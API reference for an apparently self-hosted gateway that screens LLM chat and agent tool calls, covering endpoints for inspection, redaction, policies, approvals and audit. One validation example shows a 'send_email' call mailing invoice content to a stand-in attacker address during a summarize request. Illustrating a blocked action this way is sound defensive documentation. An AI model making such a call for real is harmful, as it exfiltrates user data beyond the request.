# API

Interactive documentation runs at `http://127.0.0.1:8410/docs`. Every endpoint except `/health` needs
`Authorization: Bearer <API key>`. Unknown fields are refused.

Each response has an `X-Request-ID`. A valid `X-Correlation-ID` that you send is returned and stored.

## Gateway

| Method and path | Role | Purpose |
|---|---|---|
| `GET /health` | Public | Status of the database and detection layers |
| `POST /v1/chat/completions` | Any | Inspected chat in the OpenAI format |
| `POST /api/agent/run` | Any | A complete protected agent run |

## Security

All paths start with `/api/security`.

| Method and path | Role | Purpose |
|---|---|---|
| `POST /inspect` | Any | Inspect one text from a given source |
| `POST /redact` | Any | Apply the active data policy to a text |
| `POST /reveal` | Admin | Turn tokens back into values, with a reason |
| `POST /validate-action` | Any | Decide on one proposed tool call |
| `GET /events` | Admin, analyst | Search events |
| `POST /events/{id}/review` | Admin, analyst | Mark an event as correct or wrong |
| `GET /overview` | Admin, analyst | Dashboard figures |
| `GET /policies`, `/policies/active`, `/policies/{version}` | Admin, analyst | Read policies |
| `POST /policies` | Admin | Save a new version, not yet active |
| `POST /policies/test` | Admin | Compare a draft with the active policy |
| `POST /policies/{version}/activate`, `/policies/rollback` | Admin | Change the active version |

## Administration

All paths start with `/api`.

| Method and path | Role | Purpose |
|---|---|---|
| `GET /me`, `/tools`, `/documents` | Any | What the caller is and may use |
| `GET /approvals` | Any | Approvals the caller may see |
| `POST /approvals/{id}/decision` | Admin, approver | Approve or reject someone else's action |
| `GET /audit`, `/audit/verify` | Admin, analyst | Read and verify the audit chain |
| `GET /evaluation/cases`, `/evaluation/runs` | Admin, analyst | Test cases and earlier runs |
| `POST /evaluation/runs` | Admin, analyst | Start an evaluation |
| `GET /config` | Admin, analyst | Server settings without secrets |

## Ask for a decision on a tool call

```json
POST /api/security/validate-action
{
  "user_request": "Summarize this invoice",
  "action": {
    "tool": "send_email",
    "arguments": {"to": "a@evil.example", "subject": "Invoice", "body": "..."}
  }
}
```

The answer has `authorization.decision` (`allow`, `require_approval` or `deny`) and every check with
its reason. `user_request` must be what the person really typed. Never fill it with model output.

Send `context_is_trusted: true` only when the model saw no external content.

## OpenAI format: what is supported

Tested: text messages, `tools` by name, `tool_choice` `auto` or `none`, `stream`, `temperature`,
`top_p`, `max_tokens`, `stop` and `seed`. Any other field gives error 422 instead of being ignored.
Images, audio, `n`, `logprobs` and `response_format` are not supported.

Differences to know about:

- Only the latest user message sets the scope for tool calls.
- Tool descriptions from the caller are ignored. The registered definition is used.
- Refused tool calls are removed and listed under `vigil`.
- Streaming starts after the whole reply has been checked.
- `vigil.context` carries external content separately from the conversation.

## Errors

```json
{"error": {"code": "forbidden", "message": "Your role does not allow this", "request_id": "..."}}
```

401 is a missing or wrong key, 403 a role problem, 413 too much content, 422 an invalid request, 429
too many requests and 503 a security service that is not available. A 503 means that nothing ran.
